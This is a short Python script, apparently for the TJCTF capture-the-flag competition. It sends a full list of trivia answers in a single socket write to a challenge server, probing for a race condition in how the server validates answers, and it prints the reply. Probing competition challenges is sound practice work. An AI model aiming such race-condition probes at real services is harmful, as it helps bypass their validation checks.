#!/usr/bin/env python3
"""Race condition probe: send multiple answers in one socket write before validation."""
import socket, time

answers = [
    "1964",
    "I will uphold academic and personal integrity in the TJ community.",
    "200",
    "Clash Royale",
    "Marine Biology",
    "Chappy Asel",
    "Mike Elias",
    "Eve Chase",
    "skip",
    "flag",
    "tjctf{",
]

# Send all at once before server gets to validate
big = '\n'.join(answers) + '\n'
s = socket.create_connection(('tjc.tf', 31003), timeout=15)
s.send(big.encode())

s.settimeout(30)
buf=b''
try:
    while True:
        c = s.recv(8192)
        if not c: break
        buf += c
        if b'denied' in buf and b'Correct!' in buf:
            # keep reading a bit more
            pass
except socket.timeout:
    pass
s.close()
print(buf.decode(errors='replace'))
